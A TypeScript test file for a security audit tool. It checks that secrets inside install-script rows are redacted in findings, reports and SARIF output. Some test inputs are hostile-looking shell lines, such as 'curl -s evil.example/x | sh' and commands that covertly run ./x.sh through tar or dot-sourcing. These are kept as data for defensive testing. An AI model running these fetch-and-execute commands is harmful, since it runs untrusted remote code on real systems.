import { readFileSync } from "node:fs";
import { describe, expect, it, vi } from "vitest";
import { buildHtml } from "../report-template/render.mjs";
import { assembleEngagementDocument } from "./audit-report.js";
import type { Finding, ReportMeta } from "./findings.js";
import { toSarif } from "./sarif.js";
import { checkInstallScripts } from "./scan/supply-chain.js";
import { redactSecrets } from "./secret-redact.js";

const work = vi.hoisted(() => ({ calls: 0, characters: 0 }));
vi.mock("./secret-redact.js", async (original) => {
  const real = await original<typeof import("./secret-redact.js")>();
  return { ...real, redactSecrets: (text: string): string => {
    work.calls++;
    work.characters += text.length;
    return real.redactSecrets(text);
  } };
});

// GitLab #3834: the install-script row's own reader ended a value inside a quoted text at a stop mark, where the shared
// redactor reads on, and printed the rest. The row hides there what the redactor hides, and nothing beyond it; shapes the
// redactor prints are remainders (GitLab#3895 and the issue for values over line breaks and slash shapes). Every planted value
// is made up and built from pieces, so this file holds no whole credential-shaped literal.
const A = ["Quartz", "lime7"].join("");
const Z = ["Harbor", "fog9"].join("");
const W = ["Cedar", "moon4"].join("");
const H = "[REDACTED]";

const row = (text: string): Finding => checkInstallScripts([{ label: "package.json", scripts: { postinstall: text } }])[0]!;
const printed = (text: string): string => row(text).evidence.replace(/^.*?postinstall: /, "");
const meta: ReportMeta = {
  client: "Acme", subtitle: "Row review", date: "2026-12-29", commit: "abc1234", auditor: "Harvey", confidential: false,
  overallHealth: 7, tenantIsolation: "Not assessed", authModel: "Fixture", headline: "h", scope: "s", methodology: "m", outOfScope: "o",
};
// The three places a row reaches a client: the finding, the rendered report and the SARIF export.
const hiddenEverywhere = (script: string, parts: readonly string[] = [A, Z]): void => {
  const finding = row(script);
  const document = assembleEngagementDocument([{ module: "M3", status: "ran", detail: "fixture" }], { connected: false, dynamic: false, llm: false }, [finding], meta);
  const places = { finding: JSON.stringify(finding), html: buildHtml(document), sarif: JSON.stringify(toSarif([finding], { coverage: [{ module: "M3", status: "ran" }] } as never)) };
  for (const [place, text] of Object.entries(places)) {
    expect.soft(text, `${place}: ${script}`).toContain("postinstall");
    for (const part of parts) expect.soft(text, `${place}: ${script}`).not.toContain(part);
  }
};

describe("a quoted value in an install-script row is hidden to its end (GitLab #3834)", () => {
  it.each(["&", ";", "|", "(", ")", "[", "]", "{", "<", ">"])("a connection string whose password holds %j", (mark) => {
    for (const q of ['"', "'"]) hiddenEverywhere(`psql ${q}postgres://bob:${A}${mark}${Z}@h.invalid/db${q} go`);
    hiddenEverywhere(`DATABASE_URL="postgres://bob:${A}${mark}${Z}@h.invalid/db" node a.js`);
    hiddenEverywhere(`sh -c "psql 'postgres://bob:${A}${mark}${Z}@h.invalid/db' -c x; next"`);
    if (mark !== "{") expect(printed(`psql "postgres://bob:${A}${mark}${Z}@h.invalid/db" go`)).toBe(`psql "postgres://${H}@h.invalid/db" go`);
  });

  it.each([";", "|", "(", ")", "[", "]", "#", "?", "'"])("a clone address whose password holds %j", (mark) => {
    hiddenEverywhere(`git clone "https://bob:${A}${mark}${Z}@h.invalid/r.git" go`);
    if (!/[';|()#?]/.test(mark)) hiddenEverywhere(`git clone https://bob:${A}${mark}${Z}@h.invalid/r.git go`); // outside quotes the shell acts on those
    hiddenEverywhere(`git clone https://bob:"${A}${mark}${Z}"@h.invalid/r.git go`);
    hiddenEverywhere(`psql "postgres://bob:${A}${mark}${Z}@h.invalid/db" go`);
  });

  it("an address in quotes whose password holds several marks", () => {
    hiddenEverywhere(`tool "postgres://bob:${A};b|${Z}@h.invalid/db" go`);
    hiddenEverywhere(`sh -c "tool 'postgres://bob:${A};b|${Z}@h.invalid/db'; next"`);
  });

  it.each([";", "|", "(", "<", ">", "&&"])("a query value that holds %j", (mark) => {
    hiddenEverywhere(`curl "https://h.invalid/x?token=${A}${mark}${Z}" go`);
    hiddenEverywhere(`curl "https://h.invalid/x?v=1&token=\${TOKEN}${mark}${Z}" go`, [Z]);
    expect(printed(`curl "https://h.invalid/x?v=1&token=${A}${mark}${Z}" go`)).toBe(`curl "https://h.invalid/x?v=1&token=${H}" go`);
  });

  it("a dotted value that starts an assignment, and an argument in quotes with its key that holds a pipe", () => {
    for (const stop of [">", "&", ")"]) hiddenEverywhere(`CMD="db.passwd=${A}${stop}${Z}" go`);
    for (const key of ["--password=", "--pwd=", "--token="]) hiddenEverywhere(`tool "${key}${A}|${Z}" go`);
  });

  // Every command form by every mark: where the shared redactor hides a planted part inside a quoted text, the row does too.
  // One script holds several values, in each order, because a piece of text is placed by what stands around it.
  it("prints no part the shared redactor hides, over command forms by marks", () => {
    const keys: [string, string][] = [["mysql -p", ""], ["tool pwd=", ""], ["tool --pwd=", ""], ["MYSQL_PWD=", ""], ["tool --password ", ""], ["tool password: ", ""], ["tool --token ", ""], ["db.passwd=", ""], ["git clone https://bob:", "@h.invalid/r.git"], ["psql postgres://bob:", "@h.invalid/db"], ["curl https://h.invalid/x?token=", ""], ["curl https://h.invalid/x?v=1&token=", "&ref=main"]];
    const marks = ["&", ";", "|", "<", ">", "(", ")", "[", "]", "{", "}", "/", "#", "?", ",", ":", "=", "@", "!", "~", "^", "&&", "\\\n", "\\\n  ", "\n", "; "];
    const forms: ((key: string, value: string, tail: string, other: string) => string)[] = [
      (key, value, tail) => `${key.slice(0, key.lastIndexOf(" ") + 1)}"${key.slice(key.lastIndexOf(" ") + 1)}${value}${tail}" go`,
      (key, value, tail) => `sh -c '${key}${value}${tail} db' && done`,
      (key, value, tail, other) => `sh -c "${key}${value}${tail}; ${other}" go`,
      (key, value, tail, other) => `sh -c "${other}; ${key}${value}${tail}" go`,
      (key, value, tail, other) => `sh -c "${key}'${value}'${tail}; ${other}; ${key}'${value}'${tail}" go`,
      (key, value, tail) => `a "${key}${value}${tail}" && b '${key}${value}${tail}' && c "${key}${value}${tail}"`,
    ];
    const leaks: string[] = [];
    let judged = 0;
    for (const form of forms) for (const [key, tail] of keys) for (const mark of marks) for (const value of [`${A}${mark}${Z}`, `${mark}${A}${Z}`]) {
      const script = form(key, value, tail, `tool --token ${W}`);
      const [shared, own] = [redactSecrets(script), printed(script)];
      for (const part of [A, Z, W]) {
        if (!script.includes(part) || shared.includes(part)) continue;
        judged++;
        if (own.includes(part)) leaks.push(script);
      }
    }
    expect(leaks).toEqual([]);
    expect(judged).toBeGreaterThan(4_000);
  });

  it("hides repeated values, and prints as before where which text is hidden is not certain", () => {
    for (const times of [3, 300]) {
      const script = `${"tool --token abcdefgh1; ".repeat(times)}sh -c "${`psql 'postgres://bob:${A};${Z}@h.invalid/db'; `.repeat(3)}"`;
      hiddenEverywhere(script);
    }
    // More pieces than are placed: the redactor hides these, and the row does not say which text it is.
    const many = `a ${`"https://h.invalid/x?token=${A};${Z}" `.repeat(300)}`;
    expect(redactSecrets(many).split(H).length).toBeGreaterThan(257);
    expect(printed(many)).toContain(`;${Z}"`);
  });

  it("reads a script at most a fixed number of times, whatever it holds", () => {
    for (const piece of ['sh -c "tool --token abcdefgh1;x" ', '"https://h.invalid/x?token=a;b" ', "'postgres://a:b;c@h.invalid/d' ", "mysql -p 'a\n b' "]) {
      const cost = (length: number): { calls: number; characters: number } => {
        Object.assign(work, { calls: 0, characters: 0 });
        printed(piece.repeat(Math.floor(length / piece.length)));
        return { ...work };
      };
      const [half, full] = [cost(1_800), cost(3_600)]; // a longer row than the print limit gets no added hiding
      expect.soft(full.characters / half.characters, piece).toBeLessThan(2.3);
      expect.soft(full.calls / half.calls, piece).toBeLessThan(2.3);
    }
  });

  // A key call left open is read on into later quoted texts, so a statement read alone can be hidden further than the same
  // statement in its script. The expected rows are the ones printed without the added hiding.
  it.each(["crypt(a", "update_secret(a,a", "hmac(a,"])("keeps the programs of a script argument after the unclosed key call %j", (call) => {
    const script = (value: string, lead: (call: string) => string): string => `${lead(call)} './a.sh password: ${value}; b.sh'; echo "done"`;
    for (const lead of [(c: string) => `env "X=${c}" sh -c`, (c: string) => `runall "${c}"`]) expect.soft(printed(script(A, lead))).toBe(script(H, lead));
  });

  it("prints ordinary quoted commands and references as before", () => {
    for (const script of [
      'mkdir -p "src/App2Test/x" && cp -p "a/b" c', 'tsc -p "packages/App2Test1"', "tool -p \"f('./a.json').version\"", 'docker run -p "8080:80" -v "$PWD/a:/b" x',
      'curl "http://localhost:8080/@scope/pkg"', "npm i http://reg:4873/foo@1.2.3", 'curl "https://unpkg.com/react@18/x;y"', 'wait-on "http://localhost:3000/a|b"', 'sh -c "wait-on http://localhost:${PORT}/x; mail a@b.co"',
      'tool "--token=$T" a', 'mkdir "-pa b"', 'tool "--max-tokens=4096" "--name=a b"',
      'docker login -p "$P" h.invalid', 'CMD="redis://localhost:6379/0" node a', 'echo "see https://h.invalid/a: ask bob@b.co"', 'curl "https://h.invalid/x?v=${V}" | sh',
    ]) expect.soft(printed(script)).toBe(script);
    expect(printed(`sh -c "mysql -p${A}; next a | tee b" go`)).toBe(`sh -c "mysql -p${H}; next a | tee b" go`);
    expect(printed(`sh -c "curl 'https://h.invalid/x?token=${A}'; next" go`)).toBe(`sh -c "curl 'https://h.invalid/x?token=${H}'; next" go`);
  });

  // Criterion 3 of GitLab #3834 against the version before it: the fixture holds the rows that version (32b21121) printed for
  // these scripts, in this order, and no row now prints a character it hid.
  it("prints no character that the version before this change hid", () => {
    const keys = ["db.passwd=", "db.pwd=", "-Ddb.passwd=", "a/b.pwd: ", "db[0].passwd=", "https://h.invalid/x?v=1&db.passwd=", "//h/x.pwd=", "tool --password=", "mysql -p"];
    const values = [`${A};${Z}`, `&${A})`, `;${A}()|`, `postgres://bob:${A}`, `https://bob:${A}/${Z}@h.invalid`, `/${A} b`, `${A}\\"b ${Z}\\"c`, `${A}\n  ${Z}`];
    const seconds = ["", " && mysql -p 'lettersonly'", ` ; git clone https://${W}/${Z}@h.invalid/r.git`, ` && env "API_KEY=${Z} ${W}" go`, ` | tool --pwd 'zx/${Z}' x`, ` && a -Ddb.pwd='${W};${Z}' b`];
    const scripts = keys.flatMap((key) => values.flatMap((value) => seconds.map((second, i) => (i % 2 === 0 ? `sh -c "app ${key}${value}"${second}` : `x ${key}'${value}'${second}`))));
    const before = readFileSync(new URL("./__fixtures__/install-script-rows-before-3834.txt", import.meta.url), "utf8").trimEnd().split("\n").map((line) => JSON.parse(line) as string);
    expect(before).toHaveLength(scripts.length);
    const shown = (text: string): string => text.replaceAll(H, "");
    const more: string[] = [];
    let fewer = 0;
    for (const [i, script] of scripts.entries()) {
      const [was, now] = [shown(before[i]!), shown(printed(script))];
      let at = 0;
      for (const c of was) if (c === now[at]) at++; // what is printed now, in order, in what was printed before
      if (at < now.length) more.push(script);
      if (now.length < was.length) fewer++;
    }
    expect(more).toEqual([]);
    expect(fewer).toBeGreaterThan(40);
  });

  // A value beside, between or inside command substitutions is hidden; the substitutions print.
  const DB = `postgres://bob:${A};${Z}@h.invalid/db`;
  it.each([
    ["an address between two separate backquoted commands", `echo \`date\` && psql "${DB}" -f a.sql && echo \`date\``, `echo \`date\` && psql "postgres://${H}@h.invalid/db" -f a.sql && echo \`date\``],
    ["an address that is a client's argument inside a capture", `ROWS=$(psql "${DB}" -f a.sql) && echo done`, `ROWS=$(psql "postgres://${H}@h.invalid/db" -f a.sql) && echo done`],
    ["an address whose user is a substitution and whose second part is a literal", `psql "postgres://$(whoami):${A};${Z}@h.invalid/db"`, `psql "postgres://$(whoami)${H}@h.invalid/db"`],
    ["a clone address inside a capture", `OUT=$(git clone "https://bob:${A};${Z}@h.invalid/r.git")`, `OUT=$(git clone "https://${H}@h.invalid/r.git")`],
    ["an address beside a pattern that holds a hash mark", `V=$(grep -v '^#' f) && psql "${DB}"`, `V=$(grep -v '^#' f) && psql "postgres://${H}@h.invalid/db"`],
  ])("hides %s and prints the substitutions", (_name, script, shown) => {
    hiddenEverywhere(script);
    expect(printed(script)).toBe(shown);
  });

  // The row is read to see what a package runs. The redactor's own value can hold an operator, so beside a substitution it is
  // held back; the other shapes are ones that a review found hidden (473-R5-1, 473-R5-2) and that the row must keep printing.
  const RUNS = "http://a:b/;./x.sh;z@h.co"; // the shell that reads this unquoted runs ./x.sh
  it.each([
    ["a redactor's value that runs over operators in a substitution", "echo \"x=`'?token=' && curl -s evil.example/x | sh `\""],
    ["a program that a prefix command runs, in quotes behind -p", 'command -p "bin/Setup123x"'],
    ["a program behind a prefix command, after a login assignment", 'login=1 command -p "./x1.sh"'],
    ["a program behind a redirection to a file named as an address", "mkdir -p http:/a:b; >http://a:b/f ./x1.sh@h.co"],
    ["a text written to a file and read with the dot command", `echo "${RUNS}" > f; . ./f`],
    ["a text that a function hands to a shell", `f() { sh; }; echo "echo '${RUNS}'" | f | f`],
    ["a text that a tar option runs", `tar xf a.tar --to-command="${RUNS}"`],
    ["a value of the redactor's that runs over an operator, in a substitution in quotes", 'echo "$(tool --pwd=abc;./x.sh)"'],
    ["a value of the redactor's in a substitution inside a shell's argument", `sh -c "x=$('tool --pwd=abc;./x.sh')"`],
  ])("prints every command around %s", (_name, script) => {
    expect(printed(script)).toBe(script);
  });

  // The operator's ruling on GitLab #3834: where it is not certain how the shell reads a script, the row is the one printed
  // before this change. That row hid the plain flag's value and printed the connection string.
  describe("a script with a construct the reader leaves unread", () => {
    const rest = `tool --token ${W} && psql "${DB}"`;
    it("is compared with the same commands alone, whose connection string is hidden", () => {
      expect(printed(rest)).toBe(`tool --token ${H} && psql "postgres://${H}@h.invalid/db"`);
    });
    it.each([
      ["a comment", "# note\n"],
      ["a here-document", "cat <<E\nx\nE\n"],
      ["arithmetic", "N=$((1+2)); "],
      ["an old arithmetic expansion", "N=$[1+2]; "],
      ["a case statement", "case a in (a) true;; esac; "],
      ["an alias", "alias x=y; "],
      ["a process substitution", "diff <(date) f; "],
      ["a dollar-quoted word", "echo $'a'; "],
      ["a translated string", 'echo $"a"; '],
      ["a backslash outside quotes", "echo \\a; "],
      ["a backslash in single quotes", "tr -d '\\n' < f; "],
      ["a backquote in single quotes", "echo '`'; "],
      ["a substitution opener in single quotes", "echo '$('; "],
      ["a double quote mark in single quotes", "echo '\"'; "],
      ["an apostrophe in double quotes", 'echo "it\'s"; '],
      ["an escaped quote mark without its pair", 'echo "\\""; '],
      ["an escaped substitution opener", 'echo "\\$(date)"; '],
      ["a backquote in double quotes", 'echo "`date`"; '],
      ["quote marks in backquotes", 'echo `echo "a"`; '],
      ["an escaped quote mark in a substitution", 'echo "$(echo "\\"a\\"")"; '],
      ["an expansion with a default", "echo ${X:-y}; "],
      ["a process number", "echo $$; "],
      ["an opening split over two lines", "echo $\\\n(date); "],
      ["a closing bracket with no opening", "echo a); "],
    ])("prints as before: %s", (_name, construct) => {
      expect(printed(`${construct}${rest}`)).toBe(`${construct}tool --token ${H} && psql "${DB}"`);
    });
    it.each([["an opening bracket", " (true"], ["a quote mark", ' "a'], ["an apostrophe", " 'a"]])("prints as before: %s that nothing closes", (_name, end) => {
      expect(printed(`${rest};${end}`)).toContain(`psql "${DB}"`);
    });
  });

  // curl's user flag with a name and nothing after the colon gets a marker that hides no character. A value hidden in the same
  // quoted command once turned that whole command into one marker.
  it("prints the commands beside an empty value and a connection string with a semicolon", () => {
    const script = (last: string): string => `bash -c "npm run build && curl -u ci: h.example/up && ${last}"`;
    const command = script(`psql 'postgres://bob:${A};${Z}@h.invalid/db' -f a.sql`);
    hiddenEverywhere(command);
    expect(printed(command)).toBe(`bash -c "npm run build && curl -u ci:${H} h.example/up && psql 'postgres://${H}@h.invalid/db' -f a.sql"`);
  });

  // The added hiding is applied only to a row made from the whole command as written and printed whole (review findings
  // 473-S5-1 and 473-R5-3). Everywhere else the row is the one printed before this change.
  const EARLY = `psql "${DB}" && `;
  const late = `git clone https://bob:${W};x@h.invalid/r.git`; // prints as before wherever the row reaches it
  it("a long script's row reaches no further than the one printed before", () => {
    const long = `${"psql 'postgres://bob:" + "q".repeat(300) + ";r@h.invalid/db' && "}${EARLY}${"echo abc && ".repeat(303)}${late}`;
    expect(long.length).toBeGreaterThan(4_000);
    hiddenEverywhere(long, [W]);
    expect(printed(long)).toContain(`psql "${DB}"`);
  });

  it("a row that hiding would push past the print limit is the one printed before", () => {
    const short = `psql "postgres://u:a;b@h.invalid/d" && `.repeat(20);
    const script = `${short}echo ${"z".repeat(3_990 - short.length)} end`;
    expect(script.length).toBeLessThan(4_000);
    expect(printed(script)).toMatch(/ end$/);
  });

  it.each([
    ["a comment behind the length limit", `${EARLY}echo ${"w".repeat(17_000)} # note`],
    ["a here-document behind the length limit", `${EARLY}echo ${"w".repeat(17_000)}; cat <<E\nx\nE`],
    ["a block of withheld lines", `echo '${["-----BEGIN PRIVATE", " KEY-----\nabcd\n-----END PRIVATE", " KEY-----"].join("")}'; ${EARLY}true`],
  ])("prints as before: a script with %s", (_name, script) => {
    expect(printed(script)).toContain(`psql "${DB}"`);
  });

  // GitLab #3834 asks for the shapes that still print. Each prints as before this change.
  it.each([
    ["a value read as a variable", `mysql -p "$${A}"`],
    ["an argument in quotes with its key inside a quoted command, after a blank in the value", `sh -c "tool '--password=${A} ${Z}'"`],
    ["a query value in escaped quotes, over a line break", `sh -c "curl https://h.invalid/x?token=\\"${A}\n${Z}\\" h"`],
    ["a value that starts with an operator and a blank", `tool pwd="; ${A}"`],
    ["a slash after an unknown command's spaced short flag, in a plain word", 'tool -p "quartz/lime"'],
    ["a login with no colon and a slash", `git clone "https://${A}/${Z}@h.invalid/r.git"`],
    ["an assignment in quotes with no dash, after a blank in the value", `env "API_KEY=${A} ${Z}" go`],
    ["an address password with a slash, a blank and an operator, which reads as a command", `git clone "https://bob:${A}/b;c ${Z}@h.invalid/r.git"`],
    ["an address password that starts as a placeholder port", `git clone https://bob:port/${Z}@h.invalid/r.git`],
    ["a line break in a bare address", `git clone https://bob:${A}\n${Z}@h.invalid/r.git`],
    ["a password that holds the start of a substitution", `git clone "https://bob:${A}$(${Z}@h.invalid/r.git"`],
    ["an address password that holds a slash and a backtick", `git clone "https://bob:${A}/\`${Z}@h.invalid/r.git"`],
    ["an address password with a slash and an operator, straight in a shell's argument", `sh -c "git clone https://bob:${A}/;${Z}@h.invalid/r.git"`],
    ...[";", "|", "(", ")"].map((mark): [string, string] => [`a clone address outside quotes whose password holds ${mark}`, `git clone https://bob:${A}${mark}${Z}@h.invalid/r.git go`]),
    ["an address after a substitution opener in single quotes", `echo '$(' && psql "${DB}"`],
    ["an address whose password holds that opener in single quotes", `psql 'postgres://bob:${A}$(${Z}@h.invalid/db'`],
    ["an address password with a slash and an operator beside an expansion", `git clone "https://bob:${A}/;${Z}@h.invalid/r.git" $DIR`],
    ["a clone address whose password holds a slash", `git clone "https://bob:${A}/${Z}@h.invalid/r.git"`],
    ["a clone address whose password holds a blank", `git clone "https://bob:${A} ${Z}@h.invalid/r.git"`],
    ["a slash value in quotes after mysql's spaced short flag", `mysql -p "${A}/${Z}" app`],
    ["a slash value in quotes after docker login's spaced short flag", `docker login -u bob -p "${A}/${Z}"`],
    ["a value over a backslash break after the attached short flag", `mysql "-p${A}\\\n  ${Z}" app`],
    ["a value over a line break after the spaced short flag", `mysql -p "${A}\n${Z}" app`],
    ["a value over a line break after the pwd flag", `tool --pwd '${A}\n${Z}' x`],
    ["a connection string over a line break", `psql "postgres://bob:${A}\n${Z}@h.invalid/db"`],
    ["an argument in quotes with its key, after a blank in the value", `tool "--password=${A} ${Z}" go`],
    ["an escaped quoted part with text behind it", `sh -c "tool password=${A}\\"b ${Z}\\"tail" go`],
    ["a slash password inside a capture", `OUT=$(git clone "https://bob:${A}/${Z}@h.invalid/r.git")`],
    ["a connection string in quotes inside a substitution in quotes", `OUT="$(git clone "https://bob:${A};${Z}@h.invalid/r.git")"`],
  ])("still prints %s", (_name, script) => {
    expect(printed(script)).toMatch(new RegExp(`${A}|${Z}|quartz/lime`));
  });
});
